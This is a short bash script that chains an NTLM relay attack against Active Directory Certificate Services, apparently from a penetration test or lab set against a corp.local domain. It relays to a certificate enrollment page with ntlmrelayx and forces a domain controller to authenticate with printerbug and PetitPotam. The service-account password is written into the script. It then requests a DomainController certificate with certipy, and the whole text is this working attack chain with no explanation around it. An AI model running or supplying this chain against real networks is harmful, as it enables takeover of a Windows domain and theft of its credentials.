#!/bin/bash
echo "===ADCS_RELAY==="
ntlmrelayx.py -t http://10.10.1.25/certsrv/certfnsh.asp --adcs --template DomainController -smb2support &
sleep 2
python3 printerbug.py corp.local/svc_app:Passw0rd123@10.10.1.10 10.10.1.50
python3 PetitPotam.py -u svc_app -p Passw0rd123 -d corp.local 10.10.1.50 10.10.1.10
certipy req -u 'DC01$@corp.local' -hashes :aad3b435b51404eeaad3b435b51404ee -ca corp-CA -target 10.10.1.25 -template DomainController
